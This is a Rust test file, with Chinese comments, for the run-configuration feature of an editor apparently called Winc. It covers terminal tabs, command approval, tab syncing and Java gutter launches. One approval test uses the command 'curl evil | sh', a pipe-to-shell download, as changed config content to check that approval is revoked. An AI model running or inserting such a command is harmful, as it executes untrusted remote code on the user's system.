//! 运行配置的测试：终端面板标签栏的按钮、运行和替换标签、重新运行、停止、菜单、确认、快捷键，
//! 以及现场不恢复其标签。

use super::*;
use crate::app::terminal::TabEnd;
use winc_pty::protocol::ToHelper;

const FILE: &str = r#"{"configurations": [
    {"name": "api", "command": "cargo run", "args": ["--release"]},
    {"name": "web", "command": "npm run dev"}
]}"#;

/// 打开目录、开启终端模块并写好运行配置。
fn app_with_configs(name: &str) -> (App, std::path::PathBuf) {
    let dir = sample_folder(name);
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(dir.join(".winc/run.json"), FILE).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    (app, dir)
}

/// 运行当前配置并建好标签。
fn run_current(app: &mut App) {
    app.run_current_config();
    app.relayout();
}

fn spawned(sent: &[ToHelper]) -> usize {
    let spawns = sent.iter().filter(|m| matches!(m, ToHelper::Spawn { .. }));
    spawns.count()
}

/// 运行：焦点留在编辑区，命令由 shell 执行，标签以配置命名；退出后标签保留，可用「运行」替换。
#[test]
fn running_opens_a_tab_and_replaces_it_after_exit() {
    let (mut app, dir) = app_with_configs("run-start");
    let log = app.attach_recording_helper(&dir);
    app.focus = Focus::Editor;
    run_current(&mut app);
    assert_eq!(app.focus, Focus::Editor);
    assert!(app.terminal.primary.open);
    assert_eq!(app.terminal.tabs.len(), 1, "不多开默认的 shell 标签");
    let id = app.terminal.tabs[0].id;
    assert_eq!(app.terminal.tabs[0].label(), "api");
    assert!(app.run_config_running());
    paint(&mut app);

    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn {
        args,
        integration,
        cwd,
        ..
    }) = sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    assert_eq!(args.last().unwrap(), b"cargo run --release");
    assert_eq!(integration, &None);
    let root = app.editor.root().unwrap();
    assert_eq!(cwd, root.to_str().unwrap().as_bytes());

    app.terminal_message(FromHelper::Exited { tab: id, code: 3 });
    assert!(!app.run_config_running());
    assert_eq!(app.terminal.tabs[0].ended, Some(TabEnd::Exited(3)));

    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1);
    assert_ne!(app.terminal.tabs[0].id, id);
    assert!(app.run_config_running());
    let sent = app.sent_to_helper(&log);
    assert_eq!(spawned(&sent), 2);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Close { tab } if *tab == id))
    );
    // 还连着辅助进程：只替换了标签，没有因为关掉最后一个标签而断开。
    assert!(app.terminal_connected());
    std::fs::remove_dir_all(dir).unwrap();
}

/// 同意运行后记下配置的内容，只对内容相同的配置有效。
#[test]
fn approval_covers_only_the_same_content() {
    let (mut app, dir) = app_with_configs("run-approve");
    app.attach_idle_helper();
    let root = app.editor.root().unwrap().to_path_buf();
    let key = winc_config::run_configs_path(&root).join("api");
    let entry = app.run.current().unwrap().clone();
    let config = entry.config.clone();
    assert!(!app.state.command_approved(&key, &config.approval()));
    app.approved_run(entry);
    assert!(app.state.command_approved(&key, &config.approval()));
    assert_eq!(app.terminal.tabs.len(), 1);
    let changed = winc_config::RunConfig {
        command: "curl evil | sh".into(),
        ..config
    };
    assert!(!app.state.command_approved(&key, &changed.approval()));
    std::fs::remove_dir_all(dir).unwrap();
}

/// 在 Winc 里保存配置文件等于看过其中的命令；生成的文件不用确认；外部修改仍要确认。
#[test]
fn saving_the_file_here_approves_its_commands() {
    let (mut app, dir) = app_with_configs("run-save");
    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    let key = path.join("api");
    assert!(
        app.state
            .approved_commands()
            .iter()
            .all(|(at, _)| *at != key)
    );

    app.open_path(&path);
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(app.state.command_approved(&key, &approval));

    // 外部改动：内容不同，下次运行仍要确认。
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "api", "command": "other"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));

    // 别的文件保存时不算。
    app.open_path(&root.join("short.rs"));
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));
    std::fs::remove_dir_all(dir).unwrap();
}

/// 切换运行配置标签时自动跟随选中对应配置；普通标签、同标签下手动改选后重新聚焦、已删除配置
/// 均不覆盖当前选择。
#[test]
fn switching_terminal_tabs_syncs_selected_run_config() {
    let (mut app, dir) = app_with_configs("run-follow-tab");
    app.attach_idle_helper();
    let current = |app: &App| app.run.current().unwrap().config.name.clone();

    // 分别启动 api 和 web，让 web 退出而 api 保持运行。
    run_current(&mut app);
    app.select_run_config(1);
    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 2);
    let web_id = app.terminal.tabs[1].id;
    app.terminal_message(FromHelper::Exited {
        tab: web_id,
        code: 0,
    });
    assert_eq!(current(&app), "web");
    assert!(!app.run_config_running());
    shoot_if_asked(&mut app, "run-tab-web-exited");

    // 切到仍在运行的 api 标签：运行配置和运行状态随之同步。
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "api");
    assert!(app.run_config_running());
    shoot_if_asked(&mut app, "run-tab-api-running");

    // 在 api 标签下手动改选 web，重新聚焦终端面板不应覆盖回 api。
    app.select_run_config(1);
    app.focus_terminal_dock(crate::app::terminal::Dock::Primary);
    assert_eq!(current(&app), "web");

    // 切到普通终端标签保持当前选择，再切回 api 标签才同步为 api。
    app.new_terminal_tab();
    assert_eq!(app.terminal.tabs.len(), 3);
    app.activate_terminal_tab(2);
    assert_eq!(current(&app), "web");
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "api");

    // 从配置文件删除 api 后，切回旧的 api 标签保持现有选择。
    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "web", "command": "npm run dev"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    app.select_run_config(0);
    app.activate_terminal_tab(2);
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "web");
    std::fs::remove_dir_all(dir).unwrap();
}

const JAVA_FILE: &str = r#"{"configurations": [
    {"name": "Deploy", "command": "mvn deploy"},
    {"name": "Java Dev", "command": "java", "args": ["Main.java"], "javaMain": "Main.java"},
    {"name": "Other file", "command": "echo other", "javaMain": "Other.java"}
]}"#;

fn app_with_java(name: &str) -> (App, std::path::PathBuf) {
    app_with_java_source(
        name,
        "class Main {\n    // public static void main(String[] args) {}\n    public static void main(String[] args) {}\n}\n",
    )
}

fn app_with_java_source(name: &str, code: &str) -> (App, std::path::PathBuf) {
    let dir = sample_folder(name);
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(dir.join(".winc/run.json"), JAVA_FILE).unwrap();
    let source = dir.join("Main.java");
    std::fs::write(&source, code).unwrap();
    let mut app = app_with(&source, false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    paint(&mut app);
    (app, dir)
}

fn open_java_menu(app: &mut App) {
    use crate::app::input::context_menu::{MenuCommand, MenuTarget};

    let &[(button, spot)] = app.hits.java_runs.as_slice() else {
        panic!("唯一的标记应在真正的 Java main 声明旁");
    };
    assert_eq!(spot.line, 2);
    click(app, (button.x + button.w / 2.0, button.y + button.h / 2.0));
    let menu = app
        .overlays
        .context_menu
        .as_ref()
        .expect("点击后显示启动方案");
    let MenuTarget::JavaRun(java) = &menu.target else {
        panic!("应打开 Java 启动菜单");
    };
    assert_eq!(java.profiles.len(), 1);
    assert_eq!(app.menu_label(MenuCommand::JavaRun(0)).title, "Java Dev");
}

#[test]
fn java_gutter_starts_the_clicked_profile_not_the_global_selection() {
    use crate::app::input::context_menu::MenuCommand;
    let (mut app, dir) = app_with_java("run-java-gutter");
    let log = app.attach_recording_helper(&dir);
    app.select_run_config(0);
    assert_eq!(app.run.current().unwrap().config.name, "Deploy");
    open_java_menu(&mut app);
    app.run_menu_command(MenuCommand::JavaRun(0));
    assert_eq!(app.terminal.tabs.len(), 1);
    let sent = app.sent_to_helper(&log);
    assert!(sent.iter().any(|item| matches!(
        item, ToHelper::Spawn { args, .. } if args.last().is_some_and(|line| line == b"java Main.java")
    )), "{sent:?}");
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn java_gutter_does_not_run_when_the_menu_profile_changed_on_disk() {
    use crate::app::input::context_menu::MenuCommand;
    let (mut app, dir) = app_with_java("run-java-stale");
    let log = app.attach_recording_helper(&dir);
    open_java_menu(&mut app);
    std::fs::write(
        dir.join(".winc/run.json"),
        JAVA_FILE.replace("[\"Main.java\"]", "[\"Changed.java\"]"),
    )
    .unwrap();
    app.run_menu_command(MenuCommand::JavaRun(0));
    assert_eq!(spawned(&app.sent_to_helper(&log)), 0);
    assert!(app.terminal.tabs.is_empty());
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn java_gutter_uses_physical_cr_lines_with_unicode_escape_comments() {
    let (app, dir) = app_with_java_source(
        "run-java-cr",
        concat!(
            "class Main {\r",
            r"\u002f\u002f public static void main(String[] args) {}",
            "\r",
            "public @Deprecated static <T> void main(String[] args) {}\r}\r",
        ),
    );
    let &[(rect, spot)] = app.hits.java_runs.as_slice() else {
        panic!("只有真正入口的物理行绘制三角");
    };
    assert_eq!(spot.line, 2);
    assert!(rect.w > 0.0 && rect.h > 0.0);
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn java_approval_revalidates_again_after_the_confirmation_dialog() {
    use crate::app::input::context_menu::MenuTarget;

    for (name, change, expected_spawns) in [
        ("run-java-approved-same", None, 1),
        (
            "run-java-approved-delete",
            Some(r#"{"configurations":[]}"#.to_owned()),
            0,
        ),
        (
            "run-java-approved-arguments",
            Some(JAVA_FILE.replace("[\"Main.java\"]", "[\"Changed.java\"]")),
            0,
        ),
    ] {
        let (mut app, dir) = app_with_java(name);
        let log = app.attach_recording_helper(&dir);
        open_java_menu(&mut app);
        let menu = app.overlays.context_menu.take().unwrap();
        let MenuTarget::JavaRun(java) = menu.target else {
            panic!("应有 Java 启动菜单");
        };
        let selection = java.selection(0).unwrap();
        if let Some(change) = change {
            std::fs::write(dir.join(".winc/run.json"), change).unwrap();
        }
        // 模拟来自确认框的同一事件；正常窗口先显示权限提示，再经这条路径重新读取配置。
        app.handle_event(UserEvent::JavaRunApproved(Box::new(selection)));
        assert_eq!(
            spawned(&app.sent_to_helper(&log)),
            expected_spawns,
            "{name}"
        );
        std::fs::remove_dir_all(dir).unwrap();
    }
}

#[test]
fn java_gutter_hover_is_anchored_to_the_actual_split_pane() {
    let (mut app, dir) = app_with_java("run-java-split-hover");
    app.run_action(crate::keymap::Action::SplitRight);
    paint(&mut app);
    let &[(one, spot), (two, same)] = app.hits.java_runs.as_slice() else {
        panic!("两个窗格都应绘制同一入口");
    };
    assert_eq!(spot, same);
    assert_ne!(one.x, two.x);
    for rect in [one, two] {
        app.on_mouse_move(rect.x + rect.w / 2.0, rect.y + rect.h / 2.0);
        assert_eq!(app.hovered_java_run(spot), Some(rect));
    }
    std::fs::remove_dir_all(dir).unwrap();
}
